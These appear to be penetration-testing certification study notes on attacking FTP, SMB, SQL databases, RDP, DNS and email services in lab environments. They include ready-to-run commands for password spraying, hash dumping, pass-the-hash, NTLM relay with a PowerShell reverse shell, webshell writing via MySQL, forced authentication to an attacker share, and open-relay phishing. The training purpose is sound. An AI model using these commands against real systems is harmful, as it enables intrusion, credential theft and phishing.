---
title: "Attacking Common Services"
description: "CPTS field notes for HTB Academy module 11, Attacking Common Services: condensed concepts, exact commands and a cheat sheet."
---

## Overview
Service-specific attack techniques (as opposed to generic network recon) for the most commonly encountered services on an internal/external engagement: file shares (SMB/FTP), SQL databases (MySQL/MSSQL), RDP, DNS, and email (SMTP/POP3/O365). Introduces the module's own analytical framework: the "Concept of Attacks" (Source/Process/Privileges/Destination); and walks through a recent CVE for each service to illustrate it. Builds directly on Footprinting (04) and Password Attacks (10). Ends with a three-tier (Easy/Medium/Hard) Skills Assessment chaining multiple services together.

## Key Concepts

### The Concept of Attacks framework
A reusable mental model for analyzing *any* vulnerability, regardless of protocol: every exploit can be decomposed into a repeating 4-category cycle:
- **Source**: where the malicious/triggering information originates: Code, Libraries, Config, APIs, or User Input.
- **Process**: the code/logic that handles that information (PID, Input, Data processing, Variables, Logging).
- **Privileges**: what permission level the process runs under (System/root, User, Groups, Policies, Rules): this is why so many vulnerabilities are dangerous: the vulnerable process often runs far more privileged than the attacker.
- **Destination**: where the result lands: Local (filesystem/local process) or Network (forwarded to a remote interface).
A full exploit chain often runs this cycle **twice**: once to trigger the initial misbehavior (e.g. a parsing bug), and again using that result as the new Source to achieve the final goal (e.g. RCE). Demonstrated against Log4j (CVE-2021-44228), CoreFTP directory traversal (CVE-2022-22836), SMBGhost (CVE-2020-0796), the MSSQL `xp_dirtree` hash-theft trick, BlueKeep (CVE-2019-0708), DNS subdomain takeover, and OpenSMTPD RCE (CVE-2020-7247): each walked through as a worked two-cycle example.

### Generic service-attack approach
To attack any service: understand its purpose, how to interact with it (CLI/GUI/tools), what tools exist for it, and what you can do with access. Service misconfigurations repeat across protocols: default/weak/blank credentials, anonymous authentication, misconfigured access rights (RBAC vs ACL), and "unnecessary defaults" (OWASP Top 10 Security Misconfiguration: unused features/ports/accounts enabled, default accounts/passwords unchanged, verbose error handling, outdated security settings). Hardening = disable what isn't needed, patch management, segmentation, repeatable hardening process across dev/QA/prod.

### Finding sensitive information
Treat every service like a detective would: a single innocuous-looking piece of information (a filename, an empty file with a username as its name) can be the thread that unravels the whole chain (illustrated with an FTP->email->MSSQL RCE scenario in the module). Look for: usernames, emails, passwords, DNS records, IPs, source code, config files, PII; across file shares, email, and databases specifically in this module.

### SMB/file-share interaction
SMB over NetBIOS (TCP 139) vs native SMB over TCP/IP (TCP 445, since Windows 2000); Samba = the Linux/Unix open-source SMB implementation. MSRPC commonly rides over SMB named pipes. Windows interacts via CMD (`dir`, `net use`, `findstr`) or PowerShell (`Get-ChildItem`, `New-PSDrive`, `PSCredential` objects, `Select-String`); Linux mounts via `mount -t cifs` (requires `cifs-utils`) then uses native `find`/`grep`.

### SQL database fundamentals
MySQL (TCP 3306) and MSSQL (TCP 1433, or 2433 in "hidden" mode) are the two covered relational engines. MSSQL supports **Windows Authentication** (integrated, trusts domain-authenticated users) and **Mixed Mode** (SQL Server-managed username/password). High-value because DBs hold credentials/PII/business data and often run with highly privileged service accounts: DB access is frequently a stepping stone to OS-level code execution (`xp_cmdshell`), file read/write, or lateral movement (linked servers, NTLM hash theft via `xp_dirtree`/`xp_subdirs`).

### RDP attack surface
Beyond simple password spray/brute force: **session hijacking** via `tscon` (steal another logged-on user's session without their password, requires SYSTEM, achievable via a self-created service since services run as Local System by default; patched/no-longer-works on Server 2019) and **Pass-the-Hash over RDP** (requires enabling Restricted Admin Mode via a registry key, since it's disabled by default).

### DNS attack surface
**Zone transfer (AXFR)**: dumps an entire DNS zone with zero authentication if a server is misconfigured to allow it from any IP. **Subdomain takeover**: a dangling CNAME pointing to a deprovisioned third-party resource (S3 bucket, GitHub Pages, etc.) lets an attacker claim that resource and effectively own the subdomain under the victim's own domain: valuable for trusted-looking phishing, cookie theft, CSRF, CORS/CSP bypass; `can-i-take-over-xyz` catalogs which providers are vulnerable to this. **DNS spoofing/cache poisoning**: MITM tools (Ettercap/Bettercap) can forge DNS responses on a local network to redirect victims to attacker-controlled IPs.

### Email attack surface
MX records identify the responsible mail server(s): may point to self-hosted infra or a cloud provider (Google Workspace/`aspmx.l.google.com`, Microsoft 365/`*.mail.protection.outlook.com`, Zoho). Self-hosted SMTP/POP3/IMAP expose classic username-enumeration primitives: `VRFY`, `EXPN` (lists all members of a distribution alias, often worse than VRFY), and `RCPT TO` (enumerate via delivery acceptance). Cloud services (O365) need their own toolchain (`o365spray`, MailSniper, CredKing) since classic SMTP tricks are usually blocked/patched. **Open relay**: a misconfigured SMTP server that will relay mail from/to arbitrary third parties, letting an attacker spoof a trusted internal sender for phishing (`nmap smtp-open-relay`, `swaks` to send the test message).

## Tools & Commands
Official module cheatsheet + section commands, reproduced for exam reference:

### Attacking FTP

```
ftp 192.168.2.142                                                   # connect with the ftp client
nc -v 192.168.2.142 21                                              # connect with netcat
hydra -l user1 -P /usr/share/wordlists/rockyou.txt ftp://192.168.2.142    # brute force FTP
sudo nmap -sC -sV -p 21 192.168.2.142                               # ftp-anon NSE script + banner/version
medusa -u fiona -P /usr/share/wordlists/rockyou.txt -h 10.129.203.7 -M ftp   # brute force via Medusa
nmap -Pn -v -n -p80 -b anonymous:password@10.10.110.213 172.17.0.2  # FTP Bounce scan (-b)
# CoreFTP CVE-2022-22836 directory traversal / arbitrary file write:
curl -k -X PUT -H "Host: <IP>" --basic -u <user>:<pass> --data-binary "PoC." --path-as-is https://<IP>/../../../../../../whoops
```

### Attacking SMB

```
sudo nmap 10.129.14.128 -sV -sC -p139,445                           # version/OS fingerprint via Samba banner
smbclient -N -L //10.129.14.128                                     # null-session share listing
smbmap -H 10.129.14.128                                             # enumerate shares + permissions
smbmap -H 10.129.14.128 -r notes                                    # recursive listing of a share
smbmap -H 10.129.14.128 --download "notes\note.txt"                 # download a file
smbmap -H 10.129.14.128 --upload test.txt "notes\test.txt"          # upload a file
rpcclient -U'%' 10.10.110.17                                        # null-session RPC; then e.g. enumdomusers
./enum4linux-ng.py 10.10.11.45 -A -C                                # automated SMB enumeration
crackmapexec smb 10.10.110.17 -u /tmp/userlist.txt -p 'Company01!' --local-auth   # password spray (non-domain host)
impacket-psexec administrator:'Password123!'@10.10.110.17           # SMB-based SYSTEM shell
crackmapexec smb 10.10.110.17 -u Administrator -p 'Password123!' -x 'whoami' --exec-method smbexec   # execute a command over SMB
crackmapexec smb 10.10.110.0/24 -u administrator -p 'Password123!' --loggedon-users   # enumerate logged-on users across a subnet
crackmapexec smb 10.10.110.17 -u administrator -p 'Password123!' --sam    # dump SAM hashes
crackmapexec smb 10.10.110.17 -u Administrator -H 2B576ACBE6BCFDA7294D6BD18041B8FE   # Pass-the-Hash auth
sudo responder -I <iface>                                            # capture NetNTLMv2 via LLMNR/NBT-NS poisoning
hashcat -m 5600 hash.txt /usr/share/wordlists/rockyou.txt            # crack captured NetNTLMv2
impacket-ntlmrelayx --no-http-server -smb2support -t 10.10.110.146   # relay captured NTLM auth, dump SAM
impacket-ntlmrelayx --no-http-server -smb2support -t 192.168.220.146 -c 'powershell -e <base64-cmd>'   # relay + execute a PowerShell reverse shell
```

### Attacking SQL Databases (MySQL / MSSQL)

```
nmap -Pn -sV -sC -p1433 10.10.10.125                                 # MSSQL version/hostname enumeration
mysql -u julio -pPassword123 -h 10.129.20.13                        # connect to MySQL
sqlcmd -S SRVMSSQL\SQLEXPRESS -U julio -P 'MyPassword!' -y 30 -Y 30  # connect to MSSQL (Windows, sqlcmd)
sqsh -S 10.129.203.7 -U julio -P 'MyPassword!' -h                   # connect to MSSQL from Linux
sqsh -S 10.129.203.7 -U .\\julio -P 'MyPassword!' -h                # ...using Windows Authentication syntax (local account)
mysql> SHOW DATABASES; / USE htbusers; / SHOW TABLES; / SELECT * FROM users;
sqlcmd> SELECT name FROM master.dbo.sysdatabases
sqlcmd> USE htbusers
sqlcmd> SELECT table_name FROM htbusers.INFORMATION_SCHEMA.TABLES
sqlcmd> SELECT * FROM users
sqlcmd> EXECUTE sp_configure 'show advanced options', 1  &  RECONFIGURE
sqlcmd> EXECUTE sp_configure 'xp_cmdshell', 1  &  RECONFIGURE          # enable xp_cmdshell (needs privilege)
sqlcmd> xp_cmdshell 'whoami'                                           # OS command execution via MSSQL
mysql> SELECT "<?php echo shell_exec($_GET['c']);?>" INTO OUTFILE '/var/www/html/webshell.php'   # write a webshell via MySQL file write
mysql> show variables like "secure_file_priv";                        # check if local file read/write is allowed (empty = unrestricted)
# MSSQL file write requires enabling Ole Automation Procedures first (sp_configure), then sp_OACreate/sp_OAMethod to write a file
sqlcmd> SELECT * FROM OPENROWSET(BULK N'C:/Windows/System32/drivers/etc/hosts', SINGLE_CLOB) AS Contents   # read local files via MSSQL
mysql> select LOAD_FILE("/etc/passwd");                               # read local files via MySQL
sqlcmd> EXEC master..xp_dirtree '\\10.10.110.17\share\'                # force auth to attacker share (NTLMv2 hash capture)
sqlcmd> EXEC master..xp_subdirs '\\10.10.110.17\share\'                # same, alternate procedure
sudo impacket-smbserver share ./ -smb2support                          # listener to catch the forced-auth hash
sqlcmd> SELECT distinct b.name FROM sys.server_permissions a INNER JOIN sys.server_principals b ON a.grantor_principal_id = b.principal_id WHERE a.permission_name = 'IMPERSONATE'   # find impersonable users
sqlcmd> SELECT SYSTEM_USER; SELECT IS_SRVROLEMEMBER('sysadmin')        # check current privilege level
sqlcmd> EXECUTE AS LOGIN = 'sa'                                        # impersonate sa (run from master DB)
sqlcmd> REVERT                                                         # revert impersonation
sqlcmd> SELECT srvname, isremote FROM sysservers                       # identify linked servers (1=remote,0=linked)
sqlcmd> EXECUTE('select @@servername, @@version, system_user, is_srvrolemember(''sysadmin'')') AT [LINKED_SERVER]   # pivot query to a linked server
```

### Attacking RDP

```
nmap -Pn -p3389 192.168.2.143                                         # confirm RDP (ms-wbt-server)
crowbar -b rdp -s 192.168.220.142/32 -U users.txt -c 'password123'    # RDP password spray
hydra -L usernames.txt -p 'password123' 192.168.2.143 rdp              # RDP password spray/brute force
rdesktop -u admin -p password123 192.168.2.143                         # connect from Linux
query user                                                              # list active RDP sessions + SESSION IDs (cmd)
sc.exe create sessionhijack binpath= "cmd.exe /k tscon 2 /dest:rdp-tcp#13"   # create a SYSTEM-run service to hijack session 2
net start sessionhijack                                                # execute the RDP session-hijack service (not on Server 2019)
reg add HKLM\System\CurrentControlSet\Control\Lsa /t REG_DWORD /v DisableRestrictedAdmin /d 0x0 /f   # enable Restricted Admin Mode
xfreerdp /v:192.168.2.141 /u:admin /pth:A9FDFA038C4B75EBC76DC855DD74F0DA   # Pass-the-Hash RDP login
```

### Attacking DNS

```
nmap -p53 -Pn -sV -sC 10.10.110.213                                    # DNS version/banner
dig AXFR @ns1.inlanefreight.htb inlanefreight.htb                      # attempt a zone transfer
fierce --domain zonetransfer.me                                        # enumerate NS + attempt zone transfer
subfinder -d inlanefreight.com -v                                      # subdomain enumeration (OSINT-based)
./subbrute.py inlanefreight.com -s ./names.txt -r ./resolvers.txt      # offline/internal subdomain brute force (custom resolvers)
host support.inlanefreight.com                                         # resolve CNAME -> check for dangling/takeover-able target
# DNS spoofing: edit /etc/ettercap/etter.dns with "target.com A <attacker-ip>", then enable the dns_spoof plugin in Ettercap after ARP-poisoning both targets
```

### Attacking Email Services

```
host -t MX microsoft.com                                               # find mail servers
dig mx inlanefreight.com | grep "MX" | grep -v ";"
host -t A mail1.inlanefreight.htb.                                     # resolve a mail subdomain's A record
sudo nmap -Pn -sV -sC -p25,143,110,465,587,993,995 10.129.14.128       # enumerate common mail ports
telnet 10.10.110.20 25                                                  # manual SMTP interaction: VRFY <user> / EXPN <alias> / MAIL FROM + RCPT TO <user>
telnet 10.10.110.20 110                                                 # manual POP3 interaction: USER <name> -> +OK/-ERR
smtp-user-enum -M RCPT -U userlist.txt -D inlanefreight.htb -t 10.129.203.7   # automated SMTP user enumeration
python3 o365spray.py --validate --domain msplaintext.xyz               # check if a domain uses O365
python3 o365spray.py --enum -U users.txt --domain msplaintext.xyz      # enumerate valid O365 users
python3 o365spray.py --spray -U usersfound.txt -p 'March2022!' --count 1 --lockout 1 --domain msplaintext.xyz   # O365 password spray (lockout-safe)
hydra -L users.txt -p 'Company01!' -f 10.10.110.20 pop3                 # POP3 password spray/brute force
nmap -p25 -Pn --script smtp-open-relay 10.10.11.213                    # detect an open relay
swaks --from notifications@inlanefreight.com --to employees@inlanefreight.com --header 'Subject: Notice' --body '...' --server 10.10.11.213   # exploit an open relay (spoofed phishing test)
```

## Enumeration
Service identification from Nmap/Footprinting (modules 03/04) determines which playbook applies; always confirm version/config (anonymous FTP? null SMB session? `xp_cmdshell` already enabled? zone transfer allowed? is the domain on O365?) before attacking. MX record lookups (`host -t MX`/`dig mx`) determine whether email enumeration should target self-hosted SMTP/POP3/IMAP or a cloud provider's own toolchain.

## Exploitation / Technique Walkthrough
- **FTP**: `ftp-anon` NSE check -> anonymous login -> hunt files, or brute force (Medusa) if no anonymous access, or FTP Bounce (`-b`) to port-scan an internal host through the FTP server, or CoreFTP CVE-2022-22836 (HTTP PUT + path traversal -> arbitrary file write).
- **SMB**: null session -> share enum (smbmap/enum4linux-ng/rpcclient) -> creds found (spray via CrackMapExec) -> PsExec/smbexec/atexec for command execution -> SAM dump -> Pass-the-Hash, or force authentication (Responder/`xp_dirtree`-style tricks) and relay/crack the captured NetNTLMv2 hash.
- **MSSQL/MySQL**: valid creds -> enumerate DBs/tables/data -> enable `xp_cmdshell` for OS command execution, or read/write local files (`OPENROWSET`/`LOAD_FILE`/`INTO OUTFILE`, webshell drop), or steal the service account's hash via `xp_dirtree`/`xp_subdirs` forced-auth to a listener, or escalate via `IMPERSONATE`/`EXECUTE AS LOGIN = 'sa'`, or pivot through linked servers to a less-restricted instance.
- **RDP**: spray/brute force creds -> direct login, or (with SYSTEM already) hijack another session via `tscon` + a self-created service, or Pass-the-Hash via Restricted Admin Mode registry key + `xfreerdp /pth`.
- **DNS**: zone transfer attempt (`dig AXFR`) -> subdomain enumeration (Subfinder/Subbrute) -> check CNAMEs for dangling third-party targets -> register the resource to complete a subdomain takeover; or ARP-poison + DNS-spoof on a local segment to redirect victims.
- **Email**: MX lookup -> self-hosted (VRFY/EXPN/RCPT TO or `smtp-user-enum`) or cloud (`o365spray --validate/--enum/--spray`) user enumeration -> password spray -> mailbox access, or independently test/exploit an open relay for spoofed phishing.

### Skills Assessment scenario (3 tiers)
Easy: a server managing emails, customers, and files (chains file-share + email enumeration). Medium: an internal `inlanefreight.htb`-domain server storing emails/files, used rarely/for testing (implies weaker hardening on a low-visibility host). Hard: an internal server managing files/forms plus an unspecified database (implies MSSQL/MySQL exploitation to reach the final flag). Each targets realistically chaining multiple services from this module exactly as the "Finding Sensitive Information" section's worked example demonstrated.

## Privilege Escalation Notes
`xp_cmdshell` execution runs as the SQL Server service account: often a privileged local/domain account, making MSSQL compromise a common fast-track to high-privilege OS access. `sa`/sysadmin impersonation (`EXECUTE AS LOGIN`) is itself a privesc *within* the DB that then enables `xp_cmdshell`/file read-write even from a lower-privileged starting login. `tscon` RDP session hijacking requires SYSTEM already (so it's lateral/credential-theft, not privesc itself); SYSTEM is obtained first via a self-created service (services default to Local System) or other local privesc techniques (see module 26).

## Cheat Sheet / Quick Reference
- Always try null/anonymous auth first on FTP and SMB before brute-forcing.
- MSSQL creds in hand -> check `is_srvrolemember('sysadmin')` and linked servers (`sysservers`) immediately; look for `IMPERSONATE` grants if not already sysadmin.
- `crackmapexec`/`netexec` is the Swiss-army-knife for SMB auth testing, command exec, and hash dumping in one tool.
- Zone transfer (`dig AXFR`) is a one-shot, zero-auth way to potentially dump an entire internal DNS zone: always try it.
- A dangling CNAME returning a provider-specific "not found" error (e.g. AWS S3 `NoSuchBucket`) is a strong subdomain-takeover signal: check `can-i-take-over-xyz` for the provider.
- `EXPN` against a distribution alias can leak more usernames at once than `VRFY` ever would: always try it if VRFY is disabled.
- Password spraying (1 password, many users, careful interval) is always safer than brute force against a single account when a lockout policy might be in play: true across SMB, RDP, and email alike.

## Related HTB Machines / Labs
- Module's own 3-tier Skills Assessment (Easy/Medium/Hard) chains these services together (e.g., SMB creds found -> MSSQL access -> `xp_cmdshell` -> shell).
- HTB boxes referenced directly by the module for these attack classes: **Rabbit** (OWA brute force + malicious macro phishing), **SneakyMailer** (phishing + IMAP inbox enumeration via Netcat), **Reel** (SMTP user brute force + malicious RTF phishing). `ippsec.rocks` can be searched by technique/term to find matching HTB box walkthroughs generally.

## Gotchas & Lessons Learned
- `secure_file_priv` in MySQL and permissions on `xp_cmdshell`/`OPENROWSET`/Ole Automation Procedures in MSSQL often block the "textbook" attack: always check the actual configuration before assuming a technique will work.
- RDP session hijacking (`tscon`) no longer works on Windows Server 2019: don't rely on it against modern targets without confirming the OS version first.
- RDP Pass-the-Hash requires Restricted Admin Mode to be explicitly enabled (disabled by default): check/set the registry key before assuming a captured hash will get you GUI access.
- NTLM relay and forced-authentication techniques (`xp_dirtree`, Responder, `ntlmrelayx`) can affect other active users/sessions on shared systems: confirm these are in scope and won't disrupt business operations before using them on a live engagement.
- Exploits like BlueKeep (CVE-2019-0708) can cause target instability (BSoD): always discuss the risk with the client before running potentially destabilizing exploits, even when technically in scope.
- CVE-2012-2122 (MySQL auth-bypass via repeated incorrect-password brute force) is a timing/comparison bug, not a credential issue: don't dismiss repeated "wrong password" attempts as a dead end without checking the MySQL version.
